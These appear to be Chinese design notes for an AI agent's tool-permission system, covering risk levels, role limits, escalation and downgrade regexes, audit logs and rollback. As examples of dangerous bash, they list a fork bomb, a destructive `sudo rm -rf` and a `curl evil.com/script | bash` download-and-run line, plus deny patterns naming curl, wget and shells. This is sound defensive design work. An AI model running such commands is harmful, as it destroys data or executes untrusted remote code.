# PermissionResult

| behavior      | 含义                         |
| ------------- | ---------------------------- |
| `allow`       | 直接允许                     |
| `deny`        | 直接拒绝                     |
| `ask`         | 弹出对话框问用户             |
| `passthrough` | 工具不表态，交给通用管线决定 |



# 权限管理范式

## RBAC

**RBAC** 是 **Role-Based Access Control** 的缩写，翻译过来就是“基于角色的访问控制”。

不把权限直接给到员工，而是把权限给到“岗位（角色）”，员工再跟岗位绑定。







# 工具调用

1. 权限控制：每个工具绑定可调用的角色、资源范围、操作类型，Agent根据自己的role来调用
2. LLM 只生成意图（Intent）和参数（Parameters）
3. 工具调用前：对意图和参数进行 校验，通过则执行工具
4. 高风险操作：需要人机协同操作，并且记录审计



## 工具权限分层

将风险分为：高、中、低（或者其他更细化的分层）

- 低风险：如读数据

  日志

- 中风险：增删改数据

  意图校验、参数校验

- 高风险：支付操作、消息发送操作

  人机协同：人工审核、审计记录、回滚机制

### 四层风险模型

| 风险等级    | 典型操作           | 对应工具                                        | 控制策略                         |
| :---------- | :----------------- | :---------------------------------------------- | :------------------------------- |
| **L1 低**   | 只读查询           | `read_file`, `glob`, `grep`                     | 放行，仅记录审计                 |
| **L2 中**   | 增删改数据         | `write_file`, `edit_file`, `todo_write`         | 意图校验 + 参数校验 + 变更前快照 |
| **L3 高**   | 命令执行、网络交互 | `bash`, `subagent`，API交互                     | L2 全部 + 人工确认 + 审计记录    |
| **L4 严重** | 批量破坏、系统配置 | `bash` 中匹配到危险命令，如（rm）；系统支付操作 | 无回滚方案则禁止执行             |

### 风险属性

```python
class BaseTool(ABC):
    name: str = ""
    risk_level: int = 4  # 默认最高风险。新增工具不显式声明 = 几乎全封死
```

### 风险升级

核心思想：**风险不只看"调用了什么工具"，更要看"拿什么参数来调"。**

```
LLM 输出: bash(command="ls /tmp")
              │
              ▼
Step 1: 查工具基础等级 → bash 的基础等级 = L2（中）
              │
              ▼
Step 2: 参数升级检查 → "ls /tmp" 不匹配任何危险规则 → 保持 L2
              │
              ▼
Step 3: 最终等级 = L2 → 不弹确认框，记录变更前状态，执行
```

同一个工具，换个参数，流程就变了：

```
LLM 输出: bash(command="rm -rf ./build/")
              │
              ▼
Step 1: 查工具基础等级 → bash 的基础等级 = L2（中）
              │
              ▼
Step 2: 参数升级检查 → "rm -rf" 匹配危险命令规则 → 升级到 L3（高）
              │
              ▼
Step 3: 最终等级 = L3 → 弹确认框 + 完整审计 + 变更前快照
```

再极端一点：

```
LLM 输出: bash(command="sudo rm -rf /usr/local/")
              │
              ▼
Step 1: 查工具基础等级 → bash 的基础等级 = L2（中）
              │
              ▼
Step 2: 参数升级检查
        → "sudo" 命中拒绝列表 → 直接升级到 L4（严重）
              │
              ▼
Step 3: 最终等级 = L4 → 直接拒绝，不执行
```

**升级规则**

一组独立维护的规则，输入是参数，输出是"升级到几级"：

```python
ESCALATION_RULES = [
    # (匹配条件, 升级到等级, 原因说明)
    (lambda args: any(kw in args.get("command", "") for kw in ["rm ", "rmdir ", "del "]),
     L3, "删除文件操作"),
    (lambda args: args.get("command", "").startswith("pip install") or 
                  args.get("command", "").startswith("npm install"),
     L3, "安装外部包"),
    (lambda args: not safe_path(args.get("path", ".")),
     L3, "路径逃逸工作区"),
    (lambda args: any(kw in args.get("command", "") for kw in DENY_LIST),
     L4, "严重破坏性命令"),
]

```

每条规则只返回"要升到哪个等级"，不返回"允许/拒绝"——**等级的升降和是否允许是两层不同的事**。

**等级驱动行为**

| 最终等级 | 权限       | 审计                   | 回滚                |
| :------- | :--------- | :--------------------- | :------------------ |
| L1       | 直接放行   | 仅记录工具名+时间      | 无需                |
| L2       | 直接放行   | 记录完整参数+结果      | 变更前自动快照      |
| L3       | 需人工确认 | L2 全部 + 用户决策记录 | 快照 + 提供撤销方式 |
| L4       | 直接拒绝   | 记录企图               | 无（根本没执行）    |

### bash 引出的风险降级

bash 极为特殊：其可以放在L2，但又可以放在L3

- L2的理由：日常开发中 95% 的 bash 调用是无害的：`git status`, `ls`, `python test.py`, `npm install`, `mkdir`, `cd`, `cat`

  如果设 L3，每一个 `ls` 都要弹框确认，Agent 根本没法用

- L3的理由：bash 是图灵完备的，字符串匹配永远覆盖不全——`chmod -R 777 .`, `find . -delete`, `:(){ :|:& };:`, `curl evil.com/script | bash`，太多变体，bash的风险升级策略会变得极其复杂。

**基础等级描述的是工具的能力边界，不是使用频率。** bash 的能力边界就是"操作系统允许的一切"，这是客观事实。

1. **如果设 L2，意味着"我们认为 bash 本质上和 write_file 一样危险"**——这说不通。write_file 能写文件，bash 能格式化硬盘。能力边界根本不在一个量级。

2. **设 L3 不是让每个命令都弹框。** 需要在 L3 下面加一个**降级规则**——如果命令匹配"安全模式"（纯读取、版本控制、测试等）

   ```bash
   # 可以降级到 L2 — 纯观测，不执行任何代码
   SAFE_DOWNGRADE = [
       r"^(ls|dir|pwd|cd|echo|cat|head|tail|wc|tree)\b",
       r"^(which|where|type|env|printenv|whoami|date)\b",
       r"^(git\s+(status|log|diff|branch|show|blame|stash\s+list))\b",
       r"^(find\s+\.\s+-name\b)(?!.*-exec)",       # find -name 但没有 -exec
   ]
   
   # 绝对不降级 — 哪怕看起来无害
   NEVER_DOWNGRADE = [
       r"^(python|python3|pytest|node|npm|npx|cargo|go|rustc|javac|java|ruby|perl|php)\b",
       r"^(bash|sh|zsh|fish|pwsh|powershell)\b",      # 启动了另一个 shell
       r"^(pip|pip3|npm\s+install|cargo\s+install)\b", # 包管理器
       r"^(curl|wget)\b",                               # 下载执行
       r"^(git\s+(commit|push|checkout|merge|rebase|reset))\b",  # git 写操作
       r"^(rm|mv|cp|mkdir|touch|chmod|chown)\b",       # 文件变更
       r"^(docker|kubectl|systemctl|service)\b",        # 容器/系统控制
   ]
   ```

这样 L3 的 bash 在实际运行中，大部分无害命令自动降到 L2 放行，只有无法判定安全的命令才留在 L3 需要确认。

## 角色层

角色天生什么都不能做。必须显式赋予：

```python
{
  "role": "viewer",
  "max_risk_level": 1
}
```

```
viewer 角色 → max_risk_level = 1 → 只能调用最终等级为 L1 的工具
developer 角色 → max_risk_level = 2 → 能调用 L1、L2 的工具
admin 角色 → max_risk_level = 3 → L1-L3，但 L3 需要人工确认
```

没有配置的角色 = 默认 `max_risk_level = 0`，什么都调不了。

| 角色          | max_risk | auto_approve | 效果                               |
| :------------ | :------- | :----------- | :--------------------------------- |
| **viewer**    | 1        | 1            | 只读，全部静默放行                 |
| **assistant** | 2        | 2            | 能改文件，不能跑 bash。静默放行    |
| **developer** | 3        | 2            | 能跑 bash，L3 时弹框确认。日常主力 |
| **admin**     | 4        | 3            | 能跑一切，仅严重危险弹框。运维用   |

- **max_risk**：能执行的操作最高到哪个等级，超出直接拒绝
- **auto_approve**：在这个等级以下跳过确认直接放行，超过就弹框问用户

**运行时行为**

```
最终等级 ≤ auto_approve → 静默放行
auto_approve < 最终等级 ≤ max_risk → 弹框确认
最终等级 > max_risk → 直接拒绝
```

角色由用户手动切换，默认 developer。

## 工具规格定义

tool 写清楚该干什么、不该干什么

## 执行隔离

> 安全边界是“API层”

- LLM 只负责思考、生成指令，有相对完整的上下文
- 执行层 负责 校验和执行，不读取原始输入，只接受经过净化的结构化指令 

## 审计日志

审计日志不仅是为了记录Agent干了什么，还是为了支持**追溯和响应**

### 审计日志

- **格式：** JSONL，每行 `{time, tool, params_summary, status}`
- **保留：** 7 天，agent 启动时异步线程删一次过期日志
- 查阅方式：
  - 用户：CLI `/history` 命令
  - LLM：`show_history` 工具

## 回滚

回滚也要根据风险来

- 低风险：读操作无需回滚
- 中风险：（insert/update）变更日志+回溯
- 高风险：（delete/发邮件）人工确认+回滚
- 严重风险：系统配置、代码执行（无回滚则禁止执行）

### 文件检查点（回滚）

- **触发时机：** write_file / edit_file 执行前，备份原始内容
- **存储位置：** 内存 + `.checkpoints/` 目录，会话级别
- **回滚方式：** `rollback(file)` 撤销单文件最后修改 / `rollback(all=True)` 恢复所有
- **不考虑 bash：** rm/mv/sed/git 等不跟踪
- **不考虑跨文件依赖：** 回滚是文件级的，不推断依赖关系



## 权限控制

配置一个json文件，

```json
{
    "role":"agent_user",
    "allow":["read","write","bash"],
    "deny":["drop","delete","batch"],
    ......
}
```

